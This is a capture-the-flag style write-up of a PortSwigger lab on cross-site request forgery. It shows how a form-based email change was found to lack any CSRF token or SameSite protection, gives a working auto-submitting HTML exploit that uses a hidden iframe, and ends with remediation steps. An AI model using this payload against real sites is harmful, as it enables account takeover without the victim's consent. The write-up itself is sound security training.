# CSRF Vulnerability With No Defenses

**Lab:** CSRF vulnerability with no defenses (Apprentice)
**Category:** Cross-Site Request Forgery (CSRF)

## Problem
The email change functionality (`/my-account/change-email`) has no CSRF
protection at all — no CSRF token, no `SameSite` cookie attribute, and no
Origin/Referer validation. Any authenticated user who visits a malicious
page while logged in can have their email address changed without their
consent or knowledge.

## Discovery
1. Logged in with `wiener:peter`.
2. Submitted the "Update email" form through Burp's browser and
   intercepted the request in Proxy > HTTP history.
3. Request observed:
   ```
   POST /my-account/change-email HTTP/2
   Host: 0a....web-security-academy.net
   Cookie: session=...

   email=test%40test.com
   ```
4. No CSRF token in the request body, no `X-CSRF-Token` header, and the
   session cookie had no `SameSite` restriction — confirming the endpoint
   trusts the request based solely on the session cookie.

## Exploitation
Built an auto-submitting HTML form targeting the vulnerable endpoint,
hosted on the PortSwigger exploit server:

```html
<html>
<body>
<iframe style="display:none" name="csrf-iframe"></iframe>
<form action="https://0a....web-security-academy.net/my-account/change-email"
      method="POST" target="csrf-iframe" id="csrf-form">
  <input type="hidden" name="email" value="attacker-controlled@evil.com">
</form>
<script>document.getElementById("csrf-form").submit();</script>
</body>
</html>
```

Key details:
- `target="csrf-iframe"` submits the form into a hidden iframe so the
  victim's browser never visibly navigates away from the attacker's page.
- No CSRF token is included because the endpoint performs no such check.
- The victim's browser automatically attaches their `session` cookie to
  the cross-site POST request, since the cookie has no `SameSite`
  restriction.

## Proof of Concept
1. Pasted the HTML into the exploit server's Body field and clicked
   **Store**.
2. Verified it worked on my own account first via **View exploit**,
   confirming the email changed in the resulting request/response.
3. Changed the email value to one not already associated with an
   existing account.
4. Clicked **Deliver to victim** — the victim's email address was
   changed, confirming the lab objective was met.

## Remediation
- Add a per-session, unpredictable **CSRF token** to the form and
  validate it server-side on every state-changing request.
- Set the session cookie with `SameSite=Lax` or `SameSite=Strict`,
  which prevents the cookie from being sent on cross-site form
  submissions.
- Validate the `Origin`/`Referer` header as a defense-in-depth measure
  (not a substitute for a proper token).
- Require re-authentication (e.g. password confirmation) for sensitive
  account actions such as changing the registered email address.
